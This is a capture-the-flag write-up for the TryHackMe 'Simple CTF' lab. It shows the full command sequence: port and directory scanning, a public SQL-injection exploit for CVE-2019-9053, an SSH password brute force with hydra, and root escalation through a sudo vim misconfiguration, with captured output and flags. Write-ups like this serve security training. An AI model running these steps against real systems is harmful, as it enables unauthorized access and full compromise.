  Simple CTF - TryHackMe

## Scanning & Enumeration

**Nmap:**
nmap -Pn -n -sS -sV <IP>

Code
Found:
- 21/tcp ftp
- 80/tcp http
- 2222/tcp ssh

**Directory Enumeration:**

Show less
gobuster dir -u http://<IP> -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt

Code
Found:
- `/simple` - CMS Made Simple

## Exploitation - CVE-2019-9053

CMS Made Simple <= 2.2.9 is vulnerable to Unauthenticated SQL Injection.

Exploit used: `46635.py`

Show less
python2 46635.py -u http://<IP> --crack /usr/share/wordlists/rockyou.txt

Code

**Result:**
[+] Salt for password found: 114701
[+] Username found: mitch
[+] Email found: admin@admin.com
[+] Password found: 0c01f4468bd75d7a84c7eb73846e8d96

Code

Cracked password: `secret`

## Initial Access - SSH Brute Force

SSH was running on non-standard port `2222`.

Show less
hydra -l mitch -P /home/kali/password/small.txt ssh://<IP>:2222/ -t 16 -f -I -V

Code

Found valid pair:
[2222][ssh] host: <IP> login: mitch password: secret

Code

Login:
ssh -p 2222 mitch@<IP>

Code

## User Flag
cat /home/mitch/user.txt
G00d j0b, keep up!

Code

## Privilege Escalation - Sudo Misconfiguration

Enumeration:
sudo -l

Code

Output:
User mitch may run the following commands on Machine:
(root) NOPASSWD: /usr/bin/vim

Code

`mitch` can run `vim` as root without password. `vim` allows OS command execution.

Exploitation:
sudo vim -c ':!/bin/bash'

Code

Verification:
whoami
root

id
uid=0(root) gid=0(root) groups=0(root)

Code

## Root Flag
cat /root/root.txt

Code

## Summary

| Phase | Finding | Risk |
| :--- | :--- | :--- |
| Web | CMS Made Simple SQLi - CVE-2019-9053 | Credentials disclosure |
| Access | SSH weak password - mitch:secret | Initial access |
| Privesc | `sudo vim` NOPASSWD | Full root compromise |

**Root Cause:** Outdated CMS + Weak SSH password + Insecure sudo configuration.
